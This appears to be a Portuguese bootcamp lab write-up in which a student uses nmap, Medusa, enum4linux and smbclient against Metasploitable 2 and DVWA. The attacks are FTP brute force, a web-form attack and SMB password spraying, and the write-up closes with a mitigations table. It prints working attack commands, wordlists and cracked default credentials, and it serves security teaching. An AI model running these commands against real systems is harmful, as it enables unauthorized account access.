# DioProjectMedusa

Projeto do Bootcamp Santander na DIO, feito um bruteforce com Medusa, utilização de ferramentas como NMAP e exploração de vulnerabilidades nos protocolos FTP, Formulários Web e SMB, utilizando como laboratório o Metasploitable 2 e o Kali Linux.

## 📋 Índice

- [Objetivo](#objetivo)
- [Ambiente de Testes](#ambiente-de-testes)
- [Reconhecimento (Nmap)](#reconhecimento-nmap)
- [Ataque 1: Força Bruta em FTP](#ataque-1-força-bruta-em-ftp)
- [Ataque 2: Automação em Formulário Web (DVWA)](#ataque-2-automação-em-formulário-web-dvwa)
- [Ataque 3: Password Spraying em SMB](#ataque-3-password-spraying-em-smb)
- [Mitigações](#mitigações)
- [Aprendizados](#aprendizados)

---

## Objetivo

Criar familiaridade e aprender sobre ferramentas de scan, ferramentas de bruteforce, protocolos e vulnerabilidades, além de praticar com um laboratório seguro utilizando o Metasploitable 2.

## Ambiente de Testes

| Máquina | Sistema | IP (exemplo) | Função |
|---|---|---|---|
| Kali Linux | Kali Linux | 192.168.56.10 | Atacante |
| Metasploitable 2 | Linux (Ubuntu antigo, vulnerável) | 192.168.56.20 | Alvo |

- Rede: **host-only** (isolada da internet, apenas Kali e Metasploitable se enxergam)
- Ferramentas usadas: Nmap, Medusa, smbclient

O DVWA foi usado dentro do próprio Kali Linux, em ligação com a VM do Metasploitable 2.

## Reconhecimento (Nmap)

Antes do scan, foi feito um ping para confirmar que o IP do alvo estava válido e respondendo:

```bash
ping -c 1 192.168.56.103
```

Em seguida, o scan de portas e versões:

```bash
nmap -sV -p 21,22,80,445,139 192.168.56.103
```

Saída:

```
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-09 17:58 -0500
Nmap scan report for 192.168.56.103
Host is up (0.00029s latency).

PORT    STATE SERVICE     VERSION
21/tcp  open  ftp         vsftpd 2.3.4
22/tcp  open  ssh         OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)
80/tcp  open  http        Apache httpd 2.2.8 ((Ubuntu) DAV/2)
139/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
MAC Address: 08:00:27:A9:0A:88 (Oracle VirtualBox virtual NIC)
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel
```

**O que esse scan revelou:** o scan revelou o protocolo FTP aberto na porta 21, com uma versão conhecida por vulnerabilidade, deixando assim uma backdoor para ataque.

---

## Ataque 1: Força Bruta em FTP

### Verificação de acesso

Primeiro, acessei o FTP para ver se estava aberto para conexão:

```bash
ftp 192.168.56.103
```

Após constatar a porta aberta, criei duas wordlists:

```bash
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
```

### Comando utilizado

```bash
medusa -h 192.168.56.103 -U users.txt -P pass.txt -M ftp -t 6
```

### Wordlist

As wordlists foram criadas manualmente: `users.txt` com usuários comuns (user, msfadmin, admin, root) e `pass.txt` com senhas fracas conhecidas (123456, password, qwerty, msfadmin).

### Resultado

```
ACCOUNT FOUND: [ftp] Host: 192.168.56.103 User: msfadmin Password: msfadmin [SUCCESS]
```

O Medusa testou as combinações das duas wordlists e encontrou a credencial válida `msfadmin:msfadmin`, deixando assim expostas as credenciais de login por meio de um ataque de força bruta utilizando wordlists.

### O que isso significa na prática

Isso significa que senhas fracas, juntas com protocolos mal configurados, podem gerar brechas para atacantes invadirem o sistema. Na simulação foi um FTP, mas poderia ser um painel de admin web, de qualquer forma uma brecha causa danos irreversíveis ao sistema por erros que podem ser evitados. O atacante poderia ter acesso a arquivos confidenciais ao logar no FTP (.env, por exemplo, credenciais de DB). A falha na limitação de tentativas por IP corrobora para o cenário vulnerável.

---

## Ataque 2: Automação em Formulário Web (DVWA)

### Nível de segurança do DVWA testado

Não verificado/anotado no momento do teste.

### Ferramenta e comando utilizado

```bash
medusa -h 192.168.56.103 -U users.txt -P pass.txt -M http \
  -m PAGE:'/dvwa/login.php' \
  -m FORM:'username=^USER^&password=^PASS^&Login=Login' \
  -m 'FAIL=Login failed' -t 6
```

### Wordlist

Foram usadas as mesmas wordlists do ataque de FTP (`users.txt` e `pass.txt`).

### Resultado

```
ACCOUNT FOUND: [http] Host: 192.168.56.103 User: msfadmin Password: 123456 [SUCCESS]
ACCOUNT FOUND: [http] Host: 192.168.56.103 User: admin Password: 123456 [SUCCESS]
ACCOUNT FOUND: [http] Host: 192.168.56.103 User: root Password: 123456 [SUCCESS]
ACCOUNT FOUND: [http] Host: 192.168.56.103 User: user Password: msfadmin [SUCCESS]
ACCOUNT FOUND: [http] Host: 192.168.56.103 User: msfadmin Password: password [SUCCESS]
ACCOUNT FOUND: [http] Host: 192.168.56.103 User: user Password: qwerty [SUCCESS]
ACCOUNT FOUND: [http] Host: 192.168.56.103 User: user Password: 123456 [SUCCESS]
```

Ao testar manualmente a credencial `msfadmin:123456` direto no navegador, o login não funcionou, ou seja, nenhuma das credenciais que o Medusa mostrou era válida de verdade. Então todo esse resultado foi um falso positivo.

### Observações

Como nenhuma credencial funcionou de verdade, dá pra concluir que o Medusa nunca conseguiu identificar um login que falhou durante todo o ataque. O motivo provável é o token anti-CSRF do formulário de login do DVWA (`user_token`), um campo escondido que muda toda vez que a página carrega e que o servidor valida antes até da senha. Como o comando usado manda só `username` e `password` fixos, sem pegar esse token antes de cada tentativa, o DVWA deve ter rejeitado todas as requisições por token inválido, e a mensagem de erro que voltou não era o texto exato que coloquei em `-m FAIL='Login failed'`. Sem bater com essa string de falha, o Medusa marcou tudo como sucesso.

Mas isso não quer dizer que o formulário estava protegido de verdade. Ao testar manualmente a credencial `admin:password` (usuário e senha padrão conhecidos do DVWA), o login funcionou normal. Ou seja, a vulnerabilidade de fundo, uma credencial fraca e previsível, continua existindo e dá pra explorar. O CSRF só impediu que esse ataque automatizado específico, feito do jeito simples sem tratar o token, conseguisse confirmar isso. Um atacante que automatizasse a captura do token antes de cada tentativa (dá pra fazer com scripts mais elaborados) ainda conseguiria o mesmo acesso que eu consegui manualmente. Então o CSRF mitigou só parte do problema, não resolveu a causa raiz (senha fraca/padrão), diferente do FTP, onde não tinha proteção nenhuma e o ataque automatizado funcionou do início ao fim.

---

## Ataque 3: Password Spraying em SMB

### Enumeração de usuários

Primeiro, enumero quais usuários estão ativos, usando o comando com todas as técnicas possíveis de enumeração:

```bash
enum4linux -a 192.168.56.103 | tee enum4_output.txt
```

A flag `-a` instrui o enum4linux a rodar todas as técnicas de enumeração disponíveis (usuários, compartilhamentos, política de senha, grupos, etc.) de uma vez. O `tee` salva a saída completa em `enum4_output.txt` ao mesmo tempo que exibe na tela.

**Usuários encontrados:**

A enumeração retornou 34 contas via RID cycling, sem precisar de nenhuma credencial. O próprio enum4linux mostrou que o servidor permite sessão nula (`Server allows sessions using username '', password ''`), ou seja, a enumeração anônima estava habilitada.

A maioria são contas de sistema/serviço padrão do Unix (sem uso prático para login interativo): `games`, `nobody`, `bind`, `proxy`, `syslog`, `www-data`, `news`, `bin`, `mail`, `distccd`, `proftpd`, `dhcp`, `daemon`, `sshd`, `man`, `lp`, `gnats`, `libuuid`, `telnetd`, `sys`, `klog`, `postfix`, `list`, `irc`, `ftp`, `tomcat55`, `sync`, `uucp`.

As contas mais relevantes para um ataque de password spraying (possíveis logins humanos/administrativos) são:

- `root`
- `msfadmin`
- `user`
- `service`
- `backup`
- `postgres`
- `mysql`

Além disso, a enumeração de compartilhamentos mostrou o share `tmp` acessível para mapeamento e listagem sem autenticação nenhuma (`Mapping: OK Listing: OK`), o que por si só já expõe conteúdo do servidor a qualquer atacante não autenticado.

Após enumerar e listar os usuários, abri o arquivo salvo para revisar manualmente a saída completa e selecionar os usuários relevantes para a próxima etapa:

```bash
less enum4_output.txt
```

### Password Spraying

Com base nos usuários identificados na enumeração, criei duas wordlists: `smb_users.txt`, com os usuários selecionados como mais relevantes (`user`, `msfadmin`, `service`), e `senhas_spray.txt`, com senhas comuns a serem testadas (`password`, `123456`, `Welcome123`, `msfadmin`).

```bash
medusa -h 192.168.56.103 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```

Foram feitas 12 tentativas no total (3 usuários x 4 senhas).

### Resultado

```
ACCOUNT FOUND: [smbnt] Host: 192.168.56.103 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
```

A credencial `msfadmin:msfadmin` foi encontrada, com acesso permitido ao compartilhamento administrativo `ADMIN$`. Ou seja, não foi só um login válido, foi acesso em nível administrativo no sistema via SMB.

### Validação manual do acesso

Para confirmar o acesso de forma independente da ferramenta de ataque, usei o `smbclient` para listar os compartilhamentos com a credencial encontrada:

```bash
smbclient -L //192.168.56.103 -U msfadmin
```

Saída:

```
Password for [WORKGROUP\msfadmin]:

        Sharename       Type      Comment
        ---------       ----      -------
        print$          Disk      Printer Drivers
        tmp             Disk      oh noes!
        opt             Disk
        IPC$            IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
        ADMIN$          IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
        msfadmin        Disk      Home Directories
Reconnecting with SMB1 for workgroup listing.

        Server               Comment
        ---------            -------

        Workgroup            Master
        ---------            -------
        WORKGROUP            METASPLOITABLE
```

A credencial foi validada manualmente: a senha foi aceita e a listagem de compartilhamentos voltou certinha, incluindo um share próprio do usuário (`msfadmin`, Home Directories), confirmando o acesso que o password spraying encontrou.

### Por que essa estratégia é diferente de força bruta tradicional

A estratégia é diferente porque, no lugar de testar várias senhas para um único usuário (o que pode gerar bloqueios), testa várias senhas possíveis para vários usuários, deixando assim um lapso menor para rastreamento.

---

## Mitigações

| Serviço | Vulnerabilidade explorada | Mitigação recomendada | Por quê |
|---|---|---|---|
| FTP | Sem limite de tentativas, login anônimo | Desabilitar login anônimo, account lockout, Fail2ban | Reduz superfície de ataque e elimina tentativas ilimitadas |
| FTP | Tráfego em texto puro | Migrar para SFTP/FTPS | Evita captura de credenciais por sniffing |
| Web (DVWA) | Formulário sem limite de requisições | Rate limiting, CAPTCHA, delay progressivo | Torna automação inviável ou muito lenta |
| Web (DVWA) | Senha como única barreira | MFA | Invalida o valor de uma senha vazada sozinha |
| SMB | Enumeração de usuários exposta | Restringir enumeração anônima | Remove a lista de alvos do spraying |
| SMB | Protocolo desatualizado | Desabilitar SMBv1 | Remove vulnerabilidades conhecidas do protocolo |
| SMB | Compartilhamento (`tmp`) acessível sem autenticação | Restringir permissões de share / desabilitar acesso anônimo a compartilhamentos | Evita exposição de arquivos a quem nem tentou se autenticar |
| FTP | Versão de serviço vulnerável (vsftpd 2.3.4) | Manter serviços e versões sempre atualizados, com patch em dia | Remove vulnerabilidades já conhecidas e documentadas publicamente |
| Web (DVWA) | Ausência de proteção contra automação | CSRF já mitiga parcialmente a automação simples, mas deve ser reforçado com rate limiting/MFA | CSRF sozinho não resolve credencial fraca/previsível, como mostrado no teste |
| Geral | Credenciais fracas/previsíveis | Política de senha forte | Ataca a causa raiz: senha fácil de adivinhar |

## Aprendizados

Aprendi na prática como funciona cada tipo de ataque listado no desafio, e quais as principais vulnerabilidades a serem exploradas. Além disso, compreendi a importância da segurança no ambiente corporativo e as mitigações para cada problema. Tive um pouco de dificuldade no início, mas conforme vai fluindo você vai entendendo e tudo se encaixa. No geral, achei um bom desafio para esse bootcamp.

---

**Ambiente usado apenas para fins educacionais, em laboratório isolado (rede host-only), sem acesso a sistemas de terceiros.**
